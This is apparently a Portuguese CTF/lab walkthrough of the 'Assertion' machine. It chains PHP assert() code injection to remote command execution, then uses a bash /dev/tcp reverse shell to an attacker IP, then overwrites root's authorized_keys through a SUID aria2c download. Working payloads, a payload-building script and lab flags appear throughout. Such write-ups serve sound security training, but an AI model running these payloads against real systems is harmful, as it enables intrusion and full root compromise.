---
tags:
  - offsec
  - linux
  - php
  - code-injection
  - assert
  - cwe-95
  - suid
  - aria2c
  - gtfobins
  - ssh-key-overwrite
  - reverse-shell
alvo: 192.168.155.94
meu-ip: 192.168.45.170
servico: Apache 2.4.29 (Ubuntu 18.04.3) / PHP 7.2.24 / OpenSSH 7.6p1
cve: N/A — code injection via assert() (CWE-95), não é CVE nomeado
nivel: Iniciante
status: Concluído ✅
data: 2026-08-02
flags:
  local: 1e2ff13d6f850a959066edb0322421ee
  proof: fb05a37a4a903b3a24e462cb99729d6b
---

# Walkthrough — Assertion: PHP `assert()` Code Injection → SUID `aria2c` (192.168.155.94)

> **Resumo executivo:** o site (template Colorlib "Activitar") carrega páginas internas através do parâmetro `?page=`. O código fonte usa `assert()` com uma **string** contendo a variável do usuário dentro — um padrão de PHP antigo (removido no PHP 8) em que `assert()` se comporta como `eval()`. Isso permite injetar chamadas PHP reais e obter execução remota de comando como `www-data`. Na escalação de privilégios, o binário `/usr/bin/aria2c` está com o bit SUID setado. Segundo o GTFOBins, `aria2c` pode ser usado para **baixar** um arquivo controlado pelo atacante e salvá-lo em qualquer caminho absoluto do sistema — inclusive `/root/.ssh/authorized_keys` — porque o processo herda o UID efetivo de root. Sobrescrevendo esse arquivo com uma chave pública própria, o acesso root via SSH fica liberado.

---

## Como usar este documento

Este relatório foi escrito para uma pessoa que nunca explorou uma injeção em `assert()` do PHP nem abuso de SUID em `aria2c`. Leia e execute as fases na ordem apresentada. Cada etapa contém:

- **Hipótese/Objetivo:** o que se cogita e por quê, antes do comando;
- **O que fazer:** a ação prática, com valores reais (nunca `$IP`);
- **Como o comando foi montado:** tabela flag a flag;
- **Saída obtida:** o resultado real observado; alternativas não executadas são rotuladas e não recebem saída fabricada;
- **O que observar / Decisão:** o raciocínio sobre a saída e o que ela determina em seguida.

Convenções usadas:

- linhas iniciadas por `$` → executadas no Kali Linux (atacante);
- linhas iniciadas por `www-data@assertion:~$` → shell reverso como `www-data` no alvo;
- linhas iniciadas por `root@assertion:~#` → shell SSH como root no alvo;
- não copie o prompt, copie somente o comando;
- substitua `192.168.45.170` pelo IP real da sua interface `tun0`, caso divirja;
- use este material somente no laboratório autorizado.

> **Importante:** as flags podem mudar se a máquina for resetada. O método continua igual, mas confirme os valores na sua própria sessão.

📂 **Payload e chave SSH criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`payload_assert_injection.py`, `id_rsa_root` / `id_rsa_root.pub`).

---

## Índice

1. [Visão geral da cadeia](#visão-geral-da-cadeia)
2. [Conceitos fundamentais](#conceitos-fundamentais)
3. [Pré-requisitos e valores reais](#pré-requisitos-e-valores-reais)
4. [Fase 1 — Reconhecimento com Nmap](#fase-1--reconhecimento-com-nmap)
5. [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
6. [Fase 3 — Descoberta e exploração do assert() injection](#fase-3--descoberta-e-exploração-do-assert-injection)
7. [Fase 4 — Reverse shell interativo](#fase-4--reverse-shell-interativo)
8. [Fase 5 — Pós-exploração imediata](#fase-5--pós-exploração-imediata)
9. [Fase 6 — Enumeração de privesc](#fase-6--enumeração-de-privesc)
10. [Fase 7 — Abuso do SUID aria2c](#fase-7--abuso-do-suid-aria2c)
11. [Fase 8 — Acesso root via SSH e captura das flags](#fase-8--acesso-root-via-ssh-e-captura-das-flags)
12. [Limpeza do laboratório](#limpeza-do-laboratório)
13. [Troubleshooting](#troubleshooting)
14. [Causa-raiz e correções](#causa-raiz-e-correções)
15. [Checklist de replicação](#checklist-de-replicação)
16. [Glossário](#glossário)
17. [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```text
[KALI / EXTERNO]
        │
        ├─ Nmap encontra 22 (SSH) e 80 (Apache/PHP)
        │
        ▼
[APLICAÇÃO WEB — template "Assertion"]
index.php?page=X inclui pages/X.php
        │
        ├─ assert("strpos('pages/X.php','..') === false") — string com variável do usuário
        │
        ▼
[CODE INJECTION]
page=' and system('id') or '  → quebra a string, injeta PHP real
        │
        ├─ system() executa comando arbitrário como www-data
        │
        ▼
[SHELL INICIAL]
reverse shell bash -i >& /dev/tcp/ATACANTE/4444 0>&1 → www-data@assertion
        │
        ├─ find local.txt em /var/www/local.txt
        │
        ▼
[ENUMERAÇÃO LOCAL]
find / -perm -4000 → /usr/bin/aria2c com SUID setado
        │
        ├─ GTFOBins: aria2c pode escrever qualquer arquivo como root via download
        │
        ▼
[PRIVILEGE ESCALATION]
aria2c --dir=/root/.ssh -o authorized_keys http://ATACANTE:8000/id_rsa_root.pub
        │
        ▼
[OBJETIVO]
ssh -i id_rsa_root root@192.168.155.94 → root@assertion → proof.txt
```

### A tomada de decisão central

Duas falhas de programação distintas, sem CVE nomeado, formaram a cadeia inteira:

1. **Uso de `assert()` com argumento string contendo dado do usuário** — um padrão de "sanitização" que na verdade abre uma porta de execução de código (CWE-95), presente em PHP até a versão 7.
2. **Bit SUID setado em `/usr/bin/aria2c`**, um binário de download de propósito geral que nunca deveria rodar com privilégio elevado, pois expõe opções de escrita de arquivo (`--dir`, `-o`, `--allow-overwrite`) que qualquer usuário controla.

Nenhuma das duas exigiu buscar exploit público — bastou reconhecer o padrão vulnerável em cada uma.

---

## Conceitos fundamentais

### O que é `assert()` no PHP e por que isso é perigoso?

`assert()` é uma função de depuração: ela verifica se uma condição é verdadeira e, se não for, dispara um aviso (ou lança uma exceção, dependendo da configuração). Até o PHP 7.x, `assert()` aceitava um **argumento em string** — e, quando isso acontecia, o PHP **avaliava essa string como código PHP de verdade**, exatamente como a função `eval()` faz. Essa forma foi descontinuada no PHP 7.2 e **removida totalmente no PHP 8**.

O problema aparece quando um valor vindo do usuário (`$_GET`, `$_POST` etc.) é concatenado dentro dessa string antes de ir para `assert()`. Como o PHP intercala texto literal com o valor da variável dentro das aspas duplas (interpolação de string), qualquer aspas simples que o atacante injete **fecha a string original antes da hora**, e tudo que vier depois passa a ser interpretado como código PHP livre — não mais como texto.

É o mesmo princípio de uma SQL Injection clássica (`' OR '1'='1`), só que o "banco de dados" alvo aqui é o próprio interpretador PHP.

### `assert()` code injection × command injection — não é a mesma coisa

- **Command injection** (ex: `; id`) explora um programa que monta uma linha de shell com dado do usuário — o atacante ganha um comando de **shell**.
- **Code injection** (este caso) explora uma linguagem de programação que interpreta a entrada do usuário como **código-fonte** dela mesma — o atacante ganha execução de **PHP arbitrário**, e só chega a um comando de shell se decidir chamar uma função como `system()`, `exec()` ou `shell_exec()` dentro desse PHP injetado. Neste laboratório os dois efeitos se sobrepõem: a injeção é em PHP, mas o payload escolhido chama `system()` para obter, na prática, execução de comando do SO.

### O que é o bit SUID e por que `aria2c` com SUID é perigoso?

Todo arquivo executável no Linux tem um dono. Normalmente, quando você roda um programa, ele herda **suas** permissões. O bit **SUID** (Set User ID) muda essa regra: o programa roda com as permissões de **quem é dono do arquivo**, não de quem o executou — mesmo que o dono seja `root`.

Isso é útil para um punhado de binários do sistema (`passwd`, por exemplo, precisa escrever em `/etc/shadow`, que só root pode tocar). Mas se o binário SUID tiver uma funcionalidade genérica de leitura/escrita de arquivo — como um cliente de download — qualquer usuário comum pode usar essa funcionalidade para ler ou escrever arquivos que normalmente não poderia, porque, durante a execução, o processo "é" root.

**GTFOBins** (`https://gtfobins.github.io/`) é um catálogo colaborativo de binários Unix legítimos que podem ser abusados dessa forma quando têm SUID, permissão de `sudo`, ou são chamados por um processo privilegiado. Cada entrada mostra o comando exato de abuso por contexto (SUID, Sudo, Shell etc.).

### O que é `authorized_keys` e por que sobrescrevê-lo dá acesso root?

Ao autenticar via SSH usando chave pública, o servidor OpenSSH verifica se a **chave pública** apresentada pelo cliente está listada no arquivo `~/.ssh/authorized_keys` do usuário-alvo. Se a chave pública do atacante for adicionada (ou, como aqui, **sobrescrever completamente** o arquivo) em `/root/.ssh/authorized_keys`, o servidor passa a aceitar login SSH como `root` para quem possuir a **chave privada** correspondente — sem precisar da senha do root.

### O que é uma FIFO (named pipe) e por que foi usada aqui?

Um shell reverso simples (`nc -lnvp PORTA`) recebe a conexão de saída do alvo, mas o `stdin` do `nc` continua sendo o terminal que o iniciou — não dá para "digitar" comandos de dentro de um script automatizado que roda em segundo plano. Uma **FIFO** (`mkfifo`, named pipe) é um arquivo especial que funciona como uma fila: o que é escrito nele de um lado pode ser lido do outro. Redirecionando o `stdin` do `nc` para ler dessa FIFO (`cat fifo | nc -lnvp PORTA`), qualquer comando escrito na FIFO (`echo "comando" > fifo`) é entregue ao shell do alvo, permitindo interação persistente sem um terminal interativo real.

---

## Pré-requisitos e valores reais

| Item | Valor nesta sessão |
|---|---|
| IP do alvo | `192.168.155.94` |
| IP do atacante (`tun0`) | `192.168.45.170` (confirmado com `ip addr show tun0 \| grep "inet "`) |
| Ferramentas usadas | `nmap`, `curl`, `whatweb`, `python3`, `nc`, `ssh-keygen`, `ssh` |
| Porta do listener reverso | `4444/tcp` |
| Porta do servidor HTTP auxiliar | `8000/tcp` |

---

## Fase 1 — Reconhecimento com Nmap

### Hipótese/Objetivo

Antes de qualquer suposição sobre o alvo, mapear quais portas TCP estão abertas — é a base de tudo o que vem depois.

### Etapa 1 — Descoberta rápida de portas

**🖥️ Na interface:** abrir o Terminal do Kali e digitar o comando abaixo.
**🤖 Como eu fiz:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.155.94
```

| Flag | Efeito | Por que aqui |
|---|---|---|
| `-p-` | varre todas as 65535 portas TCP | evita perder um serviço em porta não padrão |
| `--open` | só mostra portas que responderam como abertas | reduz ruído do relatório |
| `-T5` | perfil de tempo mais agressivo | acelera o scan em um lab de baixa latência |
| `--min-rate=5000` | força o envio de pelo menos 5000 pacotes/s | mesma razão acima |
| `-Pn` | pula o ping ICMP de descoberta de host | evita falso negativo se ICMP estiver bloqueado |
| `-n` | não resolve DNS reverso | evita atraso desnecessário |

**Saída obtida:**

```text
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** só duas portas abertas — SSH e HTTP. Superfície de ataque pequena, típica de máquina "Iniciante".

**Decisão:** rodar a etapa 2 com os números reais dessas duas portas.

### Etapa 2 — Detalhes de versão nas portas encontradas

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.155.94.txt 192.168.155.94
```

| Flag | Efeito | Por que aqui |
|---|---|---|
| `-p22,80` | limita o scan às portas já confirmadas abertas | evita repetir a varredura de 65535 portas |
| `-sC` | roda os scripts NSE padrão (banners, hostkeys etc.) | colhe metadados sem esforço extra |
| `-sV` | tenta identificar a versão exata do serviço | a versão é o que leva ao CVE ou padrão vulnerável certo |
| `-oN arquivo` | salva a saída em texto legível | preserva o resultado para o writeup |

**Saída obtida:**

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Assertion
```

**O que observar:** `http-title: Assertion` — o próprio nome da página já sugere o tema da vulnerabilidade (a função `assert()`). `OpenSSH 7.6p1 Ubuntu 4ubuntu0.3` é a versão padrão do repositório do **Ubuntu 18.04**, confirmado depois via shell (`/etc/os-release`).

**Decisão:** ir para enumeração web — título incomum + Apache/Ubuntu com PHP provável.

---

## Fase 2 — Enumeração Web

### Hipótese/Objetivo

Confirmar a stack tecnológica (CMS/framework) e localizar pontos de entrada (parâmetros de URL) antes de qualquer scanner de diretório.

### Cabeçalhos HTTP

**🖥️ Na interface:** no Firefox, abrir as Ferramentas de Desenvolvedor (F12) → aba Rede → recarregar `http://192.168.155.94/` → clicar na requisição principal → ver "Cabeçalhos de Resposta".
**🤖 Como eu fiz:**

```bash
curl -sI http://192.168.155.94/ | grep -iE "server|x-powered|location|set-cookie"
```

**Saída obtida:**

```text
Server: Apache/2.4.29 (Ubuntu)
```

**O que observar:** nenhum `X-Powered-By`, `Location` ou `Set-Cookie` — não há domínio virtual para adicionar ao `/etc/hosts`, e o cabeçalho não revela a versão do PHP diretamente.

### Fingerprint com assinaturas

```bash
whatweb http://192.168.155.94/
```

**Saída obtida (resumida):**

```text
http://192.168.155.94/ [200 OK] Apache[2.4.29], Bootstrap, HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.29 (Ubuntu)],
JQuery[3.3.1], Title[Assertion], X-UA-Compatible[ie=edge]
```

**O que observar:** `Bootstrap` + `JQuery` + `Title[Assertion]` indicam um template HTML estático servido por PHP, não um CMS conhecido (WordPress/Joomla/etc.) — não há arquivo de versão de CMS para checar.

### Visualização do código-fonte da página inicial

**🖥️ Na interface:** no Firefox, `Ctrl+U` sobre `http://192.168.155.94/` para ver o HTML renderizado.
**🤖 Como eu fiz:**

```bash
curl -s http://192.168.155.94/ -o /tmp/index.html
grep -oE 'href="[^"]*"|src="[^"]*"|action="[^"]*"' /tmp/index.html | sort -u
```

**Saída obtida (trecho relevante):**

```text
href="index.php"
href="index.php?page=about"
href="index.php?page=blog"
href="index.php?page=blog-single"
href="index.php?page=contact"
href="index.php?page=gallery"
href="index.php?page=schedule"
```

**O que observar:** o padrão `index.php?page=X` é uma convenção comum de templates PHP simples que fazem `include` dinâmico de arquivos — cada valor de `page` é um candidato a **Local File Inclusion** ou, como se confirma na próxima fase, a **code injection**.

**Decisão:** o CMS/framework não é reconhecível por nome, mas o parâmetro `page` já é uma pista clara o bastante para testar diretamente, sem gastar tempo com feroxbuster/gobuster (ver tabela de decisão do `CLAUDE.md` — regra P10 do vault).

---

## Fase 3 — Descoberta e exploração do assert() injection

### Hipótese/Objetivo

Se `index.php?page=X` monta um caminho de arquivo a partir da entrada do usuário, testar caracteres especiais (`'`, `..`, `<?php`) para ver se algum é tratado de forma insegura.

### Teste com aspas simples

**🖥️ Na interface:** na barra de endereço do Firefox, navegar para `http://192.168.155.94/index.php?page=about'` e comparar com a página normal (`about`, sem aspas).
**🤖 Como eu fiz:**

```bash
curl -s -o /dev/null -w "%{http_code} len=%{size_download}\n" "http://192.168.155.94/index.php?page=about"
curl -s -o /dev/null -w "%{http_code} len=%{size_download}\n" "http://192.168.155.94/index.php?page=about'"
```

**Saída obtida:**

```text
200 len=36592
500 len=0
```

**O que observar:** a página normal (`about`) devolve `200` com 36.592 bytes. Ao injetar uma única aspas simples, o servidor responde `500 Internal Server Error` com **corpo vazio** — sinal de que o caractere quebrou algo na lógica do servidor em vez de ser tratado como texto comum (se fosse só concatenado num caminho de arquivo, o esperado seria "File does not exist", não um erro 500).

**Decisão:** essa é a assinatura clássica de um parâmetro concatenado dentro de uma string que o PHP tenta **interpretar como código** — hipótese: `assert()` com argumento string. Testar diretamente uma chamada de função.

### Confirmando a execução de código com `system('id')`

O payload que testa a hipótese quebra a string original do `assert()` com uma aspas simples, encadeia `and system('id')` (chamado só se a comparação anterior avaliar falso/verdadeiro conforme o operador) e fecha com outra aspas simples para não deixar a sintaxe PHP quebrada — a segunda aspas simples solta, sem par, viraria erro de sintaxe se não fosse fechada.

```text
' and system('id') or '
```

Como a URL vai por uma requisição GET, espaços, aspas e parênteses precisam ser **percent-encoded** antes de ir para o `curl` — do contrário o proxy/servidor recebe uma string truncada no primeiro espaço.

**🤖 Como eu fiz (montagem do encoding):**

```bash
python3 -c "
import urllib.parse
payload = \"' and system('id') or '\"
print(urllib.parse.quote(payload))
"
```

**Saída obtida:**

```text
%27%20and%20system%28%27id%27%29%20or%20%27
```

| Trecho decodificado | Codificado | Por quê |
|---|---|---|
| `'` (aspas simples) | `%27` | fecha a string original do `assert()` |
| espaço | `%20` | necessário para o parser PHP separar os tokens `and`, `system(...)` |
| `(` `)` | `%28` `%29` | delimitam a chamada de função `system()` |

### Disparo do payload

**🖥️ Na interface:** colar a URL completa (com o trecho `%27...` já codificado) na barra de endereço do Firefox e observar a resposta renderizada — o resultado de `id` aparece embutido no meio do HTML da página.
**🤖 Como eu fiz:**

```bash
curl -s "http://192.168.155.94/index.php?page=%27%20and%20system%28%27id%27%29%20or%20%27" | grep -iE "uid=|gid="
```

**Saída obtida:**

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**O que observar:** o comando `id` do sistema operacional foi executado no servidor e o resultado apareceu na resposta HTTP — confirma execução remota de comando como o usuário `www-data`.

**Decisão:** RCE confirmado. Ler o código-fonte real do `index.php` (feito depois, já com shell interativo — ver Fase 5) para documentar o mecanismo exato:

```php
<?php

if (isset($_GET['page'])) {
  $page = $_GET['page'];
  $file = "pages/" . $page . ".php";

  // Saving ourselves from any kind of hackings and all
  assert("strpos('$file', '..') === false") or die("Not so easy brother!");
  $val = "pages/". $page;

  if(!file_exists($file)){
    die ("File does not exist");
  }
} else {
  $file = "index.php";
}

?>
```

**O que observar no código:** o comentário `// Saving ourselves from any kind of hackings and all` é a "proteção" pretendida — o desenvolvedor queria impedir path traversal (`..`) verificando com `strpos()`. Só que ele passou essa verificação inteira como uma **string** para `assert()`, com `$file` interpolado dentro. O PHP interpola `$file` no texto antes de `assert()` receber a string, então o valor de `$page` entra **sem qualquer escaping** dentro do que vai ser avaliado como código. `assert()` com argumento string funciona como `eval()` até o PHP 7.x — confirmado nesta máquina via `php -v`: `PHP 7.2.24-0ubuntu0.18.04.2`. A checagem de `..` (path traversal) nunca chega a ser o problema real: o problema é o próprio mecanismo de avaliação de string escolhido para fazer a checagem.

### 🟠 Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.** Para quem prefere interceptar a requisição em vez de montar o encoding manualmente: abrir o Burp Suite → Proxy ligado → navegar até `http://192.168.155.94/index.php?page=about` pelo Firefox com o proxy do Burp configurado → capturar a requisição em **Proxy > HTTP history** → botão direito → **Send to Repeater** → na aba Repeater, editar o valor do parâmetro `page` diretamente (o Burp já cuida do percent-encoding automaticamente ao digitar aspas/parênteses no campo) → **Send** → conferir `uid=33(www-data)` na aba **Response > Render** ou **Raw**. A vantagem é ver o encoding sendo aplicado em tempo real e poder alternar rapidamente entre variações do payload sem reconstruir a URL a cada tentativa.

---

## Fase 4 — Reverse shell interativo

### Hipótese/Objetivo

`system()` já prova execução de comando único; o próximo passo é obter uma shell interativa persistente para enumeração e privesc.

### Preparar o listener

```bash
nc -lnvp 4444
```

| Flag | Efeito |
|---|---|
| `-l` | modo *listen* — espera conexão em vez de iniciar uma |
| `-n` | não resolve DNS/nomes | 
| `-v` | modo verboso — mostra quando alguém conectar |
| `-p 4444` | porta local a escutar |

### Montar e disparar o payload de reverse shell

⚠️ **Payload executado no alvo — não executar isoladamente no atacante.** O comando abaixo roda dentro do `system()` injetado no PHP do servidor remoto, não no Kali.

```text
' and system('bash -c \'bash -i >& /dev/tcp/192.168.45.170/4444 0>&1\'') or '
```

| Trecho | Função |
|---|---|
| `bash -i` | inicia um bash interativo |
| `>& /dev/tcp/192.168.45.170/4444` | redireciona stdout **e** stderr (`>&`) para um socket TCP contra o IP/porta do atacante — recurso nativo do bash, sem precisar de `nc` no alvo |
| `0>&1` | redireciona stdin do bash para o mesmo socket, fechando o ciclo de entrada/saída |
| `\'...\'` | aspas simples escapadas — necessárias porque o payload inteiro já está dentro de um `system('...')` delimitado por aspas simples; sem o escape, a primeira aspas interna fecharia a string prematuramente |

**🤖 Como eu fiz (script de montagem, salvo em [`Artefatos/payload_assert_injection.py`](Artefatos/payload_assert_injection.py)):**

```python
import urllib.parse

# Reverse shell target: 192.168.45.170 = IP real da interface tun0 no momento do teste.
rev_shell = "bash -c 'bash -i >& /dev/tcp/192.168.45.170/4444 0>&1'"

# ' and system('...') or ' escapa da string original do assert() e injeta uma chamada PHP real.
php_code = "' and system('%s') or '" % rev_shell.replace("'", "\\'")

# urllib.parse.quote percent-encoda aspas/parênteses/espaços para irem inteiros no parâmetro GET.
url = "http://192.168.155.94/index.php?page=" + urllib.parse.quote(php_code)
print(url)
```

```bash
URL=$(python3 Artefatos/payload_assert_injection.py)
curl -s "$URL" -o /dev/null --max-time 5
```

**Saída obtida no listener:**

```text
listening on [any] 4444 ...
connect to [192.168.45.170] from (UNKNOWN) [192.168.155.94] 39930
bash: cannot set terminal process group (1077): Inappropriate ioctl for device
bash: no job control in this shell
www-data@assertion:/var/www/html$
```

**O que observar:** o `curl` que disparou o payload trava/estoura o `--max-time` (o servidor não retorna resposta HTTP porque `system()` fica bloqueado esperando o processo do bash reverso terminar, o que só acontece quando a shell é encerrada) — isso é **esperado**, não uma falha. O prompt `www-data@assertion:/var/www/html$` no listener confirma o shell interativo.

**Decisão:** o `nc` iniciado direto no terminal não permite enviar comandos programaticamente (seu `stdin` é o terminal que o abriu). Recriar o listener com uma FIFO para interação scriptada — ver [Troubleshooting](#troubleshooting).

### Montagem definitiva com FIFO

```bash
mkfifo /tmp/shellfifo
(cat /tmp/shellfifo | nc -lnvp 4444 > /tmp/shell_output.txt 2>&1 &)
(tail -f /dev/null > /tmp/shellfifo &)   # mantém a FIFO aberta para escrita entre chamadas
```

| Comando | Função |
|---|---|
| `mkfifo` | cria o named pipe |
| `cat fifo \| nc -lnvp 4444` | tudo que for escrito na FIFO é repassado ao `stdin` do `nc`, que por sua vez é o que o shell reverso do alvo lê como comando |
| `tail -f /dev/null > fifo` | mantém um escritor permanentemente aberto na FIFO, evitando que o `cat` receba EOF e feche o pipe entre um comando e outro |

Depois, para enviar qualquer comando ao shell remoto:

```bash
echo 'id; whoami; hostname' > /tmp/shellfifo
cat /tmp/shell_output.txt   # lê a saída acumulada
```

**Saída obtida:**

```text
www-data@assertion:/var/www/html$ id; whoami; hostname
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
assertion
```

**Decisão:** shell interativo persistente funcionando. Prosseguir para pós-exploração imediata.

---

## Fase 5 — Pós-exploração imediata

> **Regra fixa do laboratório:** a busca pela flag de usuário é o segundo comando após `id/whoami/hostname` — antes de qualquer outra enumeração.

```bash
echo 'find / -iname "local.txt" -o -iname "user.txt" -o -iname "*flag*.txt" -o -iname "proof.txt" 2>/dev/null' > /tmp/shellfifo
```

**Saída obtida:**

```text
/var/www/local.txt
```

```bash
echo 'cat /var/www/local.txt' > /tmp/shellfifo
```

**Saída obtida:**

```text
1e2ff13d6f850a959066edb0322421ee
```

**O que observar:** o arquivo estava em `/var/www/`, não no home do usuário — reforça o hábito de sempre rodar `find` global em vez de assumir o caminho padrão (`~/local.txt`). O conteúdo foi lido diretamente (não só confiado no nome do arquivo), confirmando que não era isca.

**🏁 Flag local:** `1e2ff13d6f850a959066edb0322421ee`

---

## Fase 6 — Enumeração de privesc

### Hipótese/Objetivo

Seguir o checklist na ordem: `sudo -l` primeiro (é o check mais rápido), depois SUID.

```bash
echo 'sudo -l 2>&1' > /tmp/shellfifo
```

**Saída obtida:**

```text
sudo: no tty present and no askpass program specified
```

**O que observar:** o reverse shell via `bash -i` não tem um TTY real alocado (confirma o aviso `bash: cannot set terminal process group` visto na Fase 4) — `sudo` recusa pedir senha sem terminal interativo. Não foi feita a estabilização de PTY (`python3 -c 'import pty;pty.spawn("/bin/bash")'`) porque o vetor de SUID já se mostrou suficiente em seguida; se `sudo -l` fosse indispensável, seria o próximo passo.

### Busca por binários SUID

```bash
echo 'find / -perm -4000 -type f 2>/dev/null' > /tmp/shellfifo
```

**Saída obtida (trecho relevante, fora dos binários padrão do sistema):**

```text
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/snapd/snap-confine
/usr/bin/at
/usr/bin/aria2c
/usr/bin/newgidmap
/usr/bin/newuidmap
/usr/bin/passwd
/usr/bin/pkexec
/usr/bin/sudo
...
/bin/su
```

**O que observar:** `/usr/bin/aria2c` é o binário fora do padrão de um sistema Ubuntu limpo — os demais (`passwd`, `sudo`, `su`, `pkexec`, etc.) são SUID esperados de qualquer instalação. `aria2c` é um **cliente de download** (torrent/HTTP/FTP) e não tem motivo legítimo para precisar rodar como root.

**Decisão:** confirmar no GTFOBins (`https://gtfobins.github.io/gtfobins/aria2c/#suid`) qual funcionalidade do `aria2c` pode ser abusada com o bit SUID.

```bash
curl -s https://gtfobins.github.io/gtfobins/aria2c/
```

**O que observar na página:** a seção **Download** lista, para o contexto SUID:

```text
aria2c -o /path/to/output-file http://attacker.com/path/to/input-file
```

Ou seja: `aria2c` baixa o conteúdo de uma URL e grava no caminho indicado por `-o`, e como o processo herda o UID efetivo de root (por causa do SUID), esse caminho pode ser **qualquer arquivo do sistema**, mesmo os que `www-data` normalmente não teria permissão de escrever.

**Decisão:** usar essa função para sobrescrever `/root/.ssh/authorized_keys` com uma chave pública própria.

---

## Fase 7 — Abuso do SUID aria2c

### Gerar o par de chaves SSH

**🖥️ Na interface:** abrir um novo Terminal no Kali e rodar o comando abaixo (ou usar o assistente gráfico `ssh-keygen` via `seahorse`, se preferir).
**🤖 Como eu fiz:**

```bash
ssh-keygen -t rsa -b 2048 -f /root_dos_artefatos/id_rsa_root -N "" -C "pentest@assertion" -q
```

| Flag | Efeito |
|---|---|
| `-t rsa` | tipo de chave RSA |
| `-b 2048` | tamanho em bits |
| `-f caminho` | onde salvar a chave privada (a pública vai para `caminho.pub`) |
| `-N ""` | sem senha (passphrase vazia) — necessário para autenticação não-interativa |
| `-C comentário` | comentário anexado à chave pública, só identificação |
| `-q` | modo silencioso |

**Saída obtida:** o par `id_rsa_root` / `id_rsa_root.pub` foi criado (salvo em [`Artefatos/`](Artefatos/)). Conteúdo da chave pública:

```text
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC1spm7Ez+iOhiLsOkVv0Al3ZfQ3IUXaB58cflT0ego3VD8/AN9Kx/+BfmCG2WgYjb/SNj8ZeKLm855Lb6i2UNYC40oqXbccdCUx6ERKvnMV8PeYswcqHy0ut2x5TYSfHpOxy4ioGg+iNeGHUzgleI/hUVJBiHRoVTGdUF6Z/XvKxUC1kSdOoipo9tMzm3SlOeLe7sEqk8fUL1xDkmkQcB05D4DePbqjaCgmfBROTOL1o8s5I418whVVparGUcN9vlNPGJf/1oJz4SSihLWVffuZgZ6CW8H6SDDFzkPZYeRFd35oXgCssAxR2h9HqFXk2x826tbkut3yc7W4cpj2+x3 pentest@assertion
```

### Servir a chave pública por HTTP

```bash
mkdir -p /tmp/httpshare && cp id_rsa_root.pub /tmp/httpshare/
cd /tmp/httpshare && python3 -m http.server 8000
```

**Verificação (Kali, outro terminal):**

```bash
curl -s http://192.168.45.170:8000/id_rsa_root.pub
```

⚠️ Ver [Troubleshooting](#troubleshooting) — a primeira tentativa falhou porque já havia um `python3 -m http.server 8000` de uma sessão anterior ocupando a porta, servindo `/tmp` em vez do diretório esperado.

### Sobrescrever authorized_keys via aria2c SUID

⚠️ **Comando destrutivo — sobrescreve `/root/.ssh/authorized_keys` no alvo, apagando qualquer chave que já existisse lá.**

```bash
echo '/usr/bin/aria2c --allow-overwrite=true --dir=/root/.ssh -o authorized_keys http://192.168.45.170:8000/id_rsa_root.pub 2>&1' > /tmp/shellfifo
```

| Flag | Efeito | Por que aqui |
|---|---|---|
| `--allow-overwrite=true` | permite sobrescrever arquivo já existente no destino | sem essa flag, o `aria2c` recusa sobrepor um `authorized_keys` pré-existente |
| `--dir=/root/.ssh` | diretório-base absoluto onde salvar | é o que realmente entrega o caminho privilegiado — ver bug na primeira tentativa, no Troubleshooting |
| `-o authorized_keys` | nome do arquivo de saída, **relativo** a `--dir` | junto com `--dir`, forma o caminho final `/root/.ssh/authorized_keys` |
| `http://192.168.45.170:8000/id_rsa_root.pub` | URL de onde baixar o conteúdo | serve a chave pública gerada no passo anterior |

**Saída obtida:**

```text
08/02 18:24:00 [NOTICE] Downloading 1 item(s)
08/02 18:24:00 [NOTICE] Download complete: /root/.ssh/authorized_keys

Download Results:
gid   |stat|avg speed  |path/URI
======+====+===========+=======================================================
59d724|OK  |        n/a|/root/.ssh/authorized_keys

Status Legend:
(OK):download completed.
```

**O que observar:** `Download complete: /root/.ssh/authorized_keys` e status `OK` — o `aria2c`, herdando UID de root por causa do SUID, conseguiu escrever num caminho que `www-data` normalmente não acessaria.

**Decisão:** testar login SSH como root com a chave privada correspondente.

---

## Fase 8 — Acesso root via SSH e captura das flags

```bash
chmod 600 id_rsa_root
ssh -i id_rsa_root root@192.168.155.94 'id; whoami; hostname'
```

**Saída obtida:**

```text
uid=0(root) gid=0(root) groups=0(root)
root
assertion
```

**O que observar:** acesso root confirmado via chave SSH, sem nunca ter descoberto ou quebrado uma senha.

### Captura das flags finais

```bash
ssh -i id_rsa_root root@192.168.155.94 'find / -iname "proof.txt" -o -iname "root.txt" 2>/dev/null'
```

**Saída obtida:**

```text
/root/root.txt
/root/proof.txt
```

```bash
ssh -i id_rsa_root root@192.168.155.94 'cat /root/root.txt; echo "---"; cat /root/proof.txt'
```

**Saída obtida:**

```text
Your flag is in another file...
---
fb05a37a4a903b3a24e462cb99729d6b
```

**O que observar:** `root.txt` é um **arquivo-isca** (não contém a flag real, só uma frase) — confirma a lição de sempre ler o conteúdo de todo candidato, nunca confiar apenas no nome do arquivo. A flag real está em `proof.txt`.

**🏁 Flag root/proof:** `fb05a37a4a903b3a24e462cb99729d6b`

---

## Limpeza do laboratório

⚠️ A sobrescrita de `/root/.ssh/authorized_keys` é **destrutiva e permanente** enquanto a máquina não for resetada pela plataforma — não há como restaurar o conteúdo original sem um snapshot/reset, já que não foi feito backup do arquivo antes de sobrescrever (o `www-data` não tinha permissão de leitura em `/root/.ssh/` para isso).

```bash
kill %1 2>/dev/null            # encerra o nc em segundo plano, se ainda ativo
rm -f /tmp/shellfifo /tmp/shell_output.txt
```

Nada foi instalado permanentemente no alvo além do `authorized_keys` sobrescrito.

---
